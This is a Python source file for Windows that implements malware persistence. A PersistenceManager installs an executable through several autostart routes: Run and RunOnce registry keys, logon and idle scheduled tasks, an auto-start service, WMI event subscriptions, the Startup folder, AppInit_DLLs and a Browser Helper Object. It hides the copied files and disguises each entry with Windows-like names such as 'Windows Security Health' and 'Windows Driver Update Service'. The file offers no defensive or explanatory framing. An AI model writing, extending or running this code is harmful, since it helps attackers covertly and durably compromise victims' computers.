import os
import sys
import ctypes
import random
import string
import subprocess
import shutil
import winreg
from ctypes import wintypes
from typing import Optional, List

def is_admin() -> bool:
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False


def get_random_name(length: int = 12) -> str:
    """Generate a random filename."""
    return ''.join(random.choices(string.ascii_letters, k=length)) + '.exe'


def hide_file(path: str) -> bool:
    """Set file as hidden."""
    try:
        return ctypes.windll.kernel32.SetFileAttributesW(path, 2) != 0  # FILE_ATTRIBUTE_HIDDEN
    except:
        return False


def copy_to_location(source: str, dest: str) -> bool:
    """Copy executable to destination."""
    try:
        if os.path.exists(dest):
            return True
        shutil.copy2(source, dest)
        hide_file(dest)
        return True
    except Exception as e:
        return False


# ============================================================================
# PERSISTENCE CLASSES
# ============================================================================

class RegistryPersistence:
    
    def __init__(self, name: str = "Windows Security Health"):
        self.name = name
        self.key_path = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        self.value_name = name
    
    def establish(self, executable_path: str) -> bool:
        try:
            if not copy_to_location(executable_path, self._get_dest_path(executable_path)):
                return False
            
            key = winreg.HKEY_CURRENT_USER
            with winreg.OpenKey(key, self.key_path, 0, winreg.KEY_WRITE) as reg_key:
                winreg.SetValueEx(reg_key, self.value_name, 0, winreg.REG_SZ, executable_path)
            return True
        except Exception as e:
            return False
    
    def _get_dest_path(self, source: str) -> str:
        appdata = os.path.expanduser('~\\AppData\\Roaming')
        return os.path.join(appdata, get_random_name())


class RunOncePersistence:
    
    def __init__(self):
        self.key_path = "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"
    
    def establish(self, executable_path: str) -> bool:
        """Add to RunOnce key."""
        try:
            if not is_admin():
                return False
            
            key = winreg.HKEY_CURRENT_USER
            with winreg.OpenKey(key, self.key_path, 0, winreg.KEY_WRITE) as reg_key:
                winreg.SetValueEx(reg_key, f"Update_{get_random_name(4)}", 0, winreg.REG_SZ, executable_path)
            return True
        except:
            return False


class ScheduledTaskPersistence:
    
    def establish(self, executable_path: str) -> bool:
        """Create scheduled task for logon."""
        try:
            task_name = "WindowsUpdate" + get_random_name(4)
            cmd = f'schtasks /create /sc onlogon /tn "{task_name}" /tr "{executable_path}" /f'
            subprocess.run(cmd, shell=True, capture_output=True)
            return True
        except:
            return False
    
    def establish_on_idle(self, executable_path: str) -> bool:
        """Create task that runs when system is idle."""
        try:
            task_name = "SystemMaintenance" + get_random_name(4)
            cmd = f'schtasks /create /sc onidle /tn "{task_name}" /tr "{executable_path}" /i 1 /f'
            subprocess.run(cmd, shell=True, capture_output=True)
            return True
        except:
            return False


class ServicePersistence:
    
    def establish(self, executable_path: str) -> bool:
        """Create a service for persistence."""
        if not is_admin():
            return False
        
        service_name = "DriverUpdate" + get_random_name(4)
        
        try:
            # Create service
            cmd = f'sc create "{service_name}" binPath= "{executable_path}" start= auto'
            subprocess.run(cmd, shell=True, capture_output=True)
            
            # Set service description
            desc_cmd = f'sc description "{service_name}" "Windows Driver Update Service"'
            subprocess.run(desc_cmd, shell=True, capture_output=True)
            
            # Start service
            start_cmd = f'sc start "{service_name}"'
            subprocess.run(start_cmd, shell=True, capture_output=True)
            
            return True
        except:
            return False


class WMIEventPersistence:
    
    def establish(self, executable_path: str) -> bool:
        """Create WMI event consumer for process start."""
        if not is_admin():
            return False
        
        try:
            # Create WMI command using PowerShell
            ps_script = f'''
            $filterName = "UpdateFilter_{get_random_name(4)}"
            $consumerName = "UpdateConsumer_{get_random_name(4)}"
            $bindingName = "UpdateBinding_{get_random_name(4)}"
            
            $filterParams = @{{
                Name = $filterName
                EventNamespace = "root\subscription"
                QueryLanguage = "WQL"
                Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name='explorer.exe'"
            }}
            
            $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments $filterParams
            
            $consumerParams = @{{
                Name = $consumerName
                CommandLineTemplate = "{executable_path}"
            }}
            
            $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments $consumerParams
            
            Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
            '''
            
            subprocess.run(
                ['powershell.exe', '-Command', ps_script],
                shell=True,
                capture_output=True
            )
            return True
        except:
            return False


class StartupFolderPersistence:
    
    def establish(self, executable_path: str) -> bool:
        """Copy to startup folder."""
        try:
            startup_path = os.path.expanduser('~\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup')
            dest_path = os.path.join(startup_path, get_random_name(8) + '.lnk')
            
            if os.path.exists(startup_path):
                shutil.copy2(executable_path, dest_path)
                hide_file(dest_path)
                return True
            return False
        except:
            return False


class AppInitDLLsPersistence:
    
    def establish(self, dll_path: str) -> bool:
        """Register DLL in AppInit_DLLs."""
        if not is_admin():
            return False
        
        try:
            key_path = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows"
            key = winreg.HKEY_LOCAL_MACHINE
            
            with winreg.OpenKey(key, key_path, 0, winreg.KEY_WRITE) as reg_key:
                winreg.SetValueEx(reg_key, "AppInit_DLLs", 0, winreg.REG_SZ, dll_path)
                winreg.SetValueEx(reg_key, "LoadAppInit_DLLs", 0, winreg.REG_DWORD, 1)
            
            return True
        except:
            return False


class BrowserHelperObject:
    
    def establish(self, dll_path: str) -> bool:
        """Register BHO in registry."""
        try:
            key_path = "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Browser Helper Objects"
            key = winreg.HKEY_CURRENT_USER
            
            bho_guid = "{" + get_random_name(8) + "-" + get_random_name(4) + "-" + get_random_name(4) + "-" + get_random_name(4) + "-" + get_random_name(12) + "}"
            
            with winreg.CreateKey(key, key_path + "\\" + bho_guid) as reg_key:
                pass  # Just creating the key is enough
            
            return True
        except:
            return False


# ============================================================================
# MAIN PERSISTENCE CLASS
# ============================================================================

class PersistenceManager:
    
    def __init__(self):
        self.methods = []
        self.executable_path = sys.executable
        self.established = []
    
    def add_method(self, method):
        self.methods.append(method)
    
    def establish_all(self) -> bool:
        results = []
        
        for method in self.methods:
            try:
                if hasattr(method, 'establish'):
                    result = method.establish(self.executable_path)
                    if result:
                        self.established.append(type(method).__name__)
                        results.append(True)
            except:
                pass
        
        return len(results) > 0
    
    def establish(self) -> bool:
        # Order: Registry Run > Scheduled Task > Startup Folder > Service > WMI
        
        methods = [
            RegistryPersistence(),
            ScheduledTaskPersistence(),
            StartupFolderPersistence(),
        ]
        
        if is_admin():
            methods.extend([
                ServicePersistence(),
                WMIEventPersistence(),
                RunOncePersistence(),
            ])
        
        for method in methods:
            try:
                if method.establish(self.executable_path):
                    self.established.append(type(method).__name__)
                    return True
            except:
                continue
        
        return False
    
    def cleanup(self) -> bool:
        try:
            # Remove registry keys
            key_path = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE) as reg_key:
                try:
                    winreg.DeleteValue(reg_key, "Windows Security Health")
                except:
                    pass
            
            return True
        except:
            return False
    
    def get_established_methods(self) -> List[str]:
        return self.established
